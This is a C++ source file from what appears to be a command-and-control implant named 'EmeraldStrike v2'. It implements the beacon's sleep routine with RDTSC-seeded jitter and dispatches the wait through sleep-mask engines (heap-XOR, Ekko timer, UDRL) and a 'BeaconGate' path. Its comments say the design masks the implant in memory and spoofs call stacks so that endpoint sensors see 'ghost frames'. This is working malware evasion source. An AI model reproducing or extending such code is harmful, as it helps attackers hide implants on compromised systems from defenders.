// EmeraldStrike v2 — src/core/sleep.cc (P4-A: jitter + sleep-mask dispatch)
//
// do_sleep owns the dwell point. Jitter math unchanged from v1. After
// jitter, the call routes through the BeaconGate dispatch when a sleepmask
// COFF is loaded and beacon_gate is enabled (the Sleep runs inside the
// mask), else through the compile-time SLEEP_MASK_TYPE engine
// (src/evasion/sleep.cc: none / default heap-XOR / Ekko timer / UDRL).
// The mask engines path their actual wait through the callstack spoofer
// when INCLUDE_EVASION_CALLSTACK_SPOOF is on - the stack a sensor
// snapshots during the dwell is ghost frames.

#include "config.h"
#include "common.h"
#include "crypto.h"
#include "evasion/sleepmask.h"
#include "evasion/beacon_gate_impl.h"
#include "beacon_gate.h"

VOID do_sleep(PINSTANCE inst, DWORD ms) {
    // Jitter (v1 evasion/sleep.cc do_sleep math, unchanged): RDTSC-seeded
    // offset within ±jitter/2 of the base interval.
    if (inst->Config.jitter > 0 && ms > 0) {
        LARGE_INTEGER counter;
        counter.QuadPart = __rdtsc();
        DWORD jitter_range = (ms * inst->Config.jitter) / 100;
        if (jitter_range > 0) {
            DWORD offset = counter.LowPart % jitter_range;
            ms = ms - jitter_range / 2 + offset;
        }
    }

    // BeaconGate dispatch: when a sleepmask COFF is loaded and the
    // beacon_gate toggle is on, the Sleep call itself runs through the
    // mask engine (v1 FUNCTION_CALL shape, beacon_gate.cc dispatch).
    if (inst->bBeaconGateEnabled && inst->pfnSleepMask && inst->bSleepMaskLoaded) {
        FUNCTION_CALL fc;
        es_memset(&fc, 0, sizeof(FUNCTION_CALL));
        fc.functionPtr = (PVOID)inst->Win32.Sleep;
        fc.function    = SLEEP;
        fc.numOfArgs   = 1;
        fc.args[0]     = (ULONG_PTR)ms;
        fc.bMask       = TRUE;
        beacon_gate_dispatch(inst, &fc);
        return;
    }

#if SLEEP_MASK_TYPE == MASK_NONE
    sleep_mask_none(inst, ms);
#elif SLEEP_MASK_TYPE == MASK_EKKO
    sleep_mask_ekko(inst, ms);
#elif SLEEP_MASK_TYPE == MASK_UDRL
    sleep_mask_udrl(inst, ms);
#else
    sleep_mask_default(inst, ms);
#endif
}
